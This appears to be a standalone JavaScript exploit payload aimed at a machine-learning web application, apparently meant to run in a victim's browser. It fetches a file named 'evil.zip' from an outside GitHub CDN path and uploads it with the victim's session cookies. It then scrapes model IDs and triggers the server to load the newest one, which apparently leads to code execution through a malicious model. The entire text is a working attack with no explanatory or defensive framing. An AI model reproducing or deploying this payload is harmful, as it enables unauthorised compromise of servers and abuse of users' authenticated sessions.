(async () => {
  try {
    const r = await fetch('https://cdn.jsdelivr.net/gh/intranautic/mlweb-x@master/evil.zip');
    const b = await r.blob();
    const f = new File([b], 'evil.zip', {type: 'application/zip'});
    const fd = new FormData();
    fd.append('file', f);
    await fetch('/upload', {method: 'POST', body: fd, credentials: 'include'});
    const html = await (await fetch('/files', {credentials: 'include'})).text();
    const ids = [...html.matchAll(/\/model\/load\/(\d+)/g)].map(m => Number(m[1]));
    if (!ids.length) throw new Error('no model id');
    await fetch('/model/load/' + Math.max(...ids), {credentials: 'include'});
  } catch (e) {
    console.error('exploit failed', e);
  }
})();